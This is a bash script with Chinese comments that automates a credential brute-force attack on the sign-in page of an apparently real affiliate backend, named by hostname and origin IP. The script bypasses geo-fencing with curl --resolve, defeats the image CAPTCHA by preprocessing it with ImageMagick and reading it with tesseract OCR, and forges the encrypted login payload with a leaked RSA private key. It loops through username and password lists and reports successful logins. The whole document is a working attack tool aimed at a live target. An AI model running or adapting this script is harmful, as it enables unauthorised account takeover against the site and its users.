#!/usr/bin/env bash
# 联盟后台 /Auth/SignIn：OCR 破图形验证码 + 用泄露的 RSA 私钥离线构造 LoginInfo → 自动爆破
# 前置：curl / convert(ImageMagick) / tesseract / python3 + cryptography；已从页面 id="PublicKey" 取出 priv.pem（见 kb#686）
# 说明：本脚本为入库整理版，思路与实测脚本 ./curlbrute.sh 一致。

set -u
HOST=aff.nova88101.net
SRC=98.98.65.50                 # 源站 IP（--resolve 绕地域围栏），无需时删掉下面 H 里的 --resolve
H="--resolve ${HOST}:443:${SRC}"
BASE="https://${HOST}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
CJ=$(mktemp); DIR=$(mktemp -d)
PRIV=${1:?用法: $0 priv.pem [userlist] [passlist]}
USERLIST=${2:-users.txt}
PASSLIST=${3:-pass.txt}

# --- 1) 拿会话 + Antiforgery token ---
curl -sk $H -c "$CJ" -A "$UA" "$BASE/Password/Index" -o "$DIR/pw.html"
TOK=$(grep -o 'name="__RequestVerificationToken"[^>]*value="[^"]*"' "$DIR/pw.html" \
      | head -1 | sed 's/.*value="//;s/"$//')
[ -z "$TOK" ] && { echo "[!] 取不到 __RequestVerificationToken（可能被地域拦截）"; exit 1; }

# --- 2) OCR 取码：一张图最多尝试 3 种预处理 ---
ocr_once() {
  local png=$1 out='' i
  for try in 1 2 3; do
    case $try in
      1) convert "$png" -resize 400% -colorspace Gray -normalize -threshold 55% "$DIR/c.png" ;;
      2) convert "$png" -resize 300% -colorspace Gray -normalize -threshold 45% "$DIR/c.png" ;;
      3) convert "$png" -resize 500% -colorspace Gray -negate  -normalize -threshold 50% "$DIR/c.png" ;;
    esac
    out=$(tesseract "$DIR/c.png" stdout --psm 8 \
          -c tessedit_char_whitelist=0-9A-Za-z 2>/dev/null | tr -d '[:space:]')
    # 只接受长度 3~5 且全在白名单的结果
    if [[ $out =~ ^[0-9A-Za-z]{3,5}$ ]]; then echo "$out"; return 0; fi
  done
  return 1
}

# --- 3) 用泄露私钥离线构造 LoginInfo ---
mk_logininfo() { python3 - "$PRIV" "$1" "$2" <<'PY'
import base64,sys,time,urllib.parse
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
priv=serialization.load_pem_private_key(open(sys.argv[1],'rb').read(),None)
pub=priv.public_key()
raw=f"u={sys.argv[2]}&p={sys.argv[3]}&t={int(time.time()*1000)}".encode()
print(urllib.parse.quote(base64.b64encode(pub.encrypt(raw,padding.PKCS1v15())).decode(),safe=''))
PY
}

# --- 4) 登录：成功=IsOk:true，验证码通过但口令错=Wrong username or password. ---
try_login() {
  local u=$1 p=$2 cap li r
  curl -sk $H -b "$CJ" -c "$CJ" -A "$UA" "$BASE/Auth/CaptchaImage?v=$RANDOM$RANDOM" -o "$DIR/cap.png"
  cap=$(ocr_once "$DIR/cap.png") || return 2         # 2 = OCR 没中
  li=$(mk_logininfo "$u" "$p")
  r=$(curl -sk $H -b "$CJ" -c "$CJ" -A "$UA" -H 'X-Requested-With: XMLHttpRequest' \
        -X POST "$BASE/Auth/SignIn" \
        --data-urlencode "__RequestVerificationToken=$TOK" \
        --data-urlencode "LoginInfo=$li" \
        --data-urlencode "ValidationKey=$cap")
  echo "[$u:$p cap=$cap] $r"
  case "$r" in
    *'"IsOk":true'*) echo ">>> HIT: $u / $p"; return 0 ;;
    *"Wrong username or password"*) return 1 ;;   # 验证码已过，凭据错 → 可继续
    *) return 2 ;;                                  # 验证码错/其它 → 本轮作废
  esac
}

# --- 5) 主循环：外层遍历口令，内层遍历账号；OCR 失败则重试（保持同一凭据） ---
ok_num=$(( $(wc -l <"$USERLIST") * $(wc -l <"$PASSLIST") )); round=0
while IFS= read -r p; do
  while IFS= read -r u; do
    [ -z "$u" ] && continue
    round=$((round+1)); att=0
    while [ $att -lt 6 ]; do            # 单组凭据最多 6 次 OCR 尝试
      att=$((att+1)); try_login "$u" "$p"; rc=$?
      [ $rc -eq 0 ] && exit 0
      [ $rc -eq 1 ] && break            # 验证码通过，换下一组凭据
      sleep 1
    done
  done <"$USERLIST"
done <"$PASSLIST"
echo "[*] 跑完 $ok_num 组，未命中"